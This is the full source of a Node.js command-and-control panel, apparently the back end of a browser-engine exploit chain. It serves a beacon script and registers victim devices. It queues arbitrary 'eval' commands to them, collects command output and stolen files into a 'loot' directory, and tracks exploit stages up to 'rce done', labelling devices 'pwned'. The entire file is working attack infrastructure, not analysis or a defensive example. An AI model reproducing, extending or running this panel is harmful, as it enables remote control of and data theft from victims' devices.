'use strict';
const http = require('http'), fs = require('fs'), path = require('path');
const ROOT = path.resolve(__dirname, '..');
const PUBLIC = path.join(ROOT, 'public');
const LOOT = path.join(ROOT, 'loot');
const LOGDIR = path.join(LOOT, 'logs');
const FILEDIR = path.join(LOOT, 'files');
const NOTES = path.join(LOOT, 'notes.log');
const STATE = path.join(__dirname, 'state.json');
const PORT = process.env.ADMIN_PORT ? Number(process.env.ADMIN_PORT) : 8888;
for (const d of [LOGDIR, FILEDIR]) fs.mkdirSync(d, { recursive: true });

let state = { devices: {}, cmds: [], results: [] };
try { const s = JSON.parse(fs.readFileSync(STATE, 'utf8')); if (s && s.devices) state = s; } catch (e) {}
state.cmds = state.cmds || []; state.results = state.results || [];
let seq = 1;
const save = () => { try { fs.writeFileSync(STATE, JSON.stringify(state, null, 1)); } catch (e) {} };
const sidFor = ip => (String(ip || '').replace(/[^\w\-]/g, '').slice(0, 24) || 'anon');

const STAGES = [['start', /inside stage1_prim/], ['jsc', /jsc_base now/], ['slide', /HIT /],
  ['map', /contexts_lenght/], ['find', /V41 /], ['worker', /worker: 0x/],
  ['prim1', /Finished stage1 prim/], ['prim2', /rce done/], ['stage2', /prepare_dlopen_workers/]];

function tail(file, bytes) {
  try { const st = fs.statSync(file); const n = Math.min(st.size, bytes); const b = Buffer.alloc(n);
    const fd = fs.openSync(file, 'r'); fs.readSync(fd, b, 0, n, st.size - n); fs.closeSync(fd); return b.toString('utf8');
  } catch (e) { return ''; }
}
function scan(d) {
  const txt = d.sid ? tail(path.join(LOGDIR, d.sid + '.log'), 262144) : '';
  let idx = -1;
  if (txt) for (let i = 0; i < STAGES.length; i++) if (STAGES[i][1].test(txt)) idx = i;
  if (idx > (d.stageIdx ?? -1)) { d.stageIdx = idx; d.tested = Date.now(); }
  d.stageIdx = idx; d.stage = idx >= 0 ? STAGES[idx][0] : null;
  const last = (txt.trim().split(/\r?\n/).pop() || '');
  if (/Finished stage1 prim|rce done/.test(txt)) d.verdict = 'pwned';
  else if (/no worker via map|no worker via/.test(last)) d.verdict = 'stuck';
  else if (/contexts_lenght:0x0/.test(last)) d.verdict = 'stuck';
  else if (/TryAgain/.test(last)) d.verdict = 'retry';
  else if (Date.now() - (d.last || 0) < 15000) d.verdict = 'live';
  else d.verdict = txt ? 'stale' : 'new';
  return d;
}
const filesFor = d => {
  if (!d.sid) return [];
  try { return fs.readdirSync(FILEDIR).filter(f => f.includes('-' + d.sid + '-'))
    .map(f => { const s = fs.statSync(path.join(FILEDIR, f)); return { p: 'files/' + f, size: s.size, t: s.mtimeMs }; })
    .sort((a, b) => b.t - a.t); } catch (e) { return []; }
};
const notesFor = d => {
  if (!d.sid) return [];
  return tail(NOTES, 400000).split(/\r?\n/).filter(l => l.includes(' ' + d.sid + ' ')).slice(-60);
};

const clients = new Set();
const sse = (ev, data) => { const p = 'event: ' + ev + '\ndata: ' + JSON.stringify(data) + '\n\n';
  for (const c of clients) { try { c.write(p); } catch (e) {} } };

let tailFile = null, tailOff = 0;
setInterval(() => {
  let f = null;
  try { const l = fs.readdirSync(LOGDIR).filter(x => /\.log$/.test(x))
    .map(x => ({ x, t: fs.statSync(path.join(LOGDIR, x)).mtimeMs })).sort((a, b) => b.t - a.t);
    f = l.length ? path.join(LOGDIR, l[0].x) : null; } catch (e) {}
  if (!f) return;
  const sid = path.basename(f, '.log');
  if (f !== tailFile) { tailFile = f; try { tailOff = fs.statSync(f).size; } catch (e) { tailOff = 0; }
    sse('log', { sid, line: '--- ' + path.basename(f) + ' ---' }); }
  try { const st = fs.statSync(f); if (st.size < tailOff) tailOff = 0;
    if (st.size > tailOff) { const n = Math.min(st.size - tailOff, 131072); const b = Buffer.alloc(n);
      const fd = fs.openSync(f, 'r'); fs.readSync(fd, b, 0, n, tailOff); fs.closeSync(fd); tailOff = st.size;
      for (const line of b.toString('utf8').split(/\r?\n/)) if (line) sse('log', { sid, line }); }
  } catch (e) {}
}, 700);
setInterval(() => { for (const d of Object.values(state.devices)) if (Date.now() - (d.last || 0) < 25000) scan(d); }, 1500);

const cors = res => { res.setHeader('Access-Control-Allow-Origin', '*'); res.setHeader('Access-Control-Allow-Headers', 'content-type');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS'); res.setHeader('Cache-Control', 'no-store'); };
const json = (res, code, o) => { cors(res); res.writeHead(code, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
const body = req => new Promise(r => { let b = ''; req.on('data', c => { b += c; if (b.length > 4e6) req.destroy(); });
  req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch (e) { r({}); } }); });
const MIME = { '.js': 'text/javascript', '.html': 'text/html', '.json': 'application/json', '.log': 'text/plain',
  '.txt': 'text/plain', '.b64': 'text/plain', '.plist': 'text/xml', '.png': 'image/png', '.jpg': 'image/jpeg' };

const view = d => ({ id: d.id, info: d.info, first: d.first, last: d.last, online: Date.now() - d.last < 12000,
  ip: d.ip, sid: d.sid, cmds: d.cmds || 0, stage: d.stage || null, stageIdx: d.stageIdx ?? -1,
  verdict: d.verdict || 'new', tested: d.tested || null, files: filesFor(d).length });

const server = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x'), p = u.pathname;
  if (req.method === 'OPTIONS') { cors(res); res.writeHead(204); return res.end(); }
  if (p === '/') { cors(res); res.writeHead(200, { 'content-type': 'text/html' }); return res.end(fs.readFileSync(path.join(__dirname, 'ui.html'))); }
  if (p === '/beacon.js') { cors(res); res.writeHead(200, { 'content-type': 'text/javascript' }); return res.end(fs.readFileSync(path.join(PUBLIC, 'beacon.js'))); }
  if (p === '/run') { cors(res); res.writeHead(200, { 'content-type': 'text/html' }); return res.end(fs.readFileSync(path.join(__dirname, 'run.html'))); }

  if (p === '/api/beacon' && req.method === 'POST') {
    const b = await body(req), id = String(b.id || '').slice(0, 64);
    if (!id) return json(res, 400, { ok: false });
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString().split(',')[0].trim();
    let d = state.devices[id];
    if (!d) { d = state.devices[id] = { id, first: Date.now(), cmds: 0 }; sse('devices', { n: 1 }); }
    d.last = Date.now(); d.ip = ip; d.sid = sidFor(ip); d.info = b.info || d.info || {};
    const mine = state.cmds.filter(c => c.dev === id && c.status === 'queued');
    for (const c of mine) { c.status = 'sent'; c.sent = Date.now(); }
    scan(d); save(); sse('beat', { id, last: d.last });
    return json(res, 200, { ok: true, cmds: mine.map(c => ({ id: c.id, kind: c.kind, arg: c.arg })) });
  }
  if (p === '/api/result' && req.method === 'POST') {
    const b = await body(req);
    const rec = { id: seq++, dev: String(b.id || ''), cmd: b.cmd || 0, out: String(b.out || '').slice(0, 40000), ts: Date.now() };
    state.results.push(rec);
    const c = state.cmds.find(x => x.id === b.cmd); if (c) { c.status = 'done'; c.done = Date.now(); }
    if (state.results.length > 600) state.results = state.results.slice(-600);
    save(); sse('result', rec); return json(res, 200, { ok: true });
  }
  if (p === '/api/push' && req.method === 'POST') {
    const b = await body(req), dev = String(b.id || '');
    if (!state.devices[dev]) return json(res, 404, { ok: false, err: 'unknown device' });
    const c = { id: seq++, dev, kind: String(b.kind || 'eval'), arg: String(b.arg || ''), status: 'queued', ts: Date.now() };
    state.cmds.push(c); state.devices[dev].cmds = (state.devices[dev].cmds || 0) + 1;
    if (state.cmds.length > 800) state.cmds = state.cmds.slice(-800);
    save(); sse('cmd', c); return json(res, 200, { ok: true, cmd: c });
  }
  if (p === '/api/state') {
    const devs = Object.values(state.devices).map(scan).map(view).sort((a, b) => b.last - a.last);
    return json(res, 200, { devices: devs, results: state.results.slice(-200), cmds: state.cmds.slice(-100) });
  }
  if (p.startsWith('/api/device/')) {
    const d = state.devices[decodeURIComponent(p.slice(12))];
    if (!d) return json(res, 404, { ok: false });
    scan(d);
    const log = d.sid ? tail(path.join(LOGDIR, d.sid + '.log'), 400000).split(/\r?\n/).slice(-400) : [];
    return json(res, 200, { device: view(d), log, notes: notesFor(d), files: filesFor(d),
      cmds: state.cmds.filter(c => c.dev === d.id).slice(-30) });
  }
  if (p === '/api/loot') {
    const dev = u.searchParams.get('dev');
    if (dev) { const d = state.devices[dev]; return json(res, 200, { files: d ? filesFor(d) : [] }); }
    const out = [];
    (function walk(dir, rel) { let e = []; try { e = fs.readdirSync(dir, { withFileTypes: true }); } catch (x) { return; }
      for (const f of e) { const r = rel ? rel + '/' + f.name : f.name;
        if (f.isDirectory()) walk(path.join(dir, f.name), r);
        else { try { const s = fs.statSync(path.join(dir, f.name)); out.push({ p: r, size: s.size, t: s.mtimeMs }); } catch (y) {} } } })(LOOT, '');
    out.sort((a, b) => b.t - a.t);
    return json(res, 200, { files: out.slice(0, 800) });
  }
  if (p.startsWith('/loot/')) {
    const abs = path.resolve(LOOT, decodeURIComponent(p.slice(6)));
    if (!abs.startsWith(LOOT)) return json(res, 403, { ok: false });
    try { const s = fs.statSync(abs); cors(res);
      res.writeHead(200, { 'content-type': MIME[path.extname(abs)] || 'application/octet-stream', 'content-length': s.size });
      return fs.createReadStream(abs).pipe(res); } catch (e) { return json(res, 404, { ok: false }); }
  }
  if (p === '/api/stream') {
    cors(res); res.writeHead(200, { 'content-type': 'text/event-stream', connection: 'keep-alive', 'x-accel-buffering': 'no' });
    res.write('event: hello\ndata: {}\n\n'); clients.add(res);
    const ka = setInterval(() => { try { res.write(': ka\n\n'); } catch (e) {} }, 15000);
    req.on('close', () => { clearInterval(ka); clients.delete(res); }); return;
  }
  json(res, 404, { ok: false });
});
server.listen(PORT, () => console.log('panel http://0.0.0.0:' + PORT + '/'));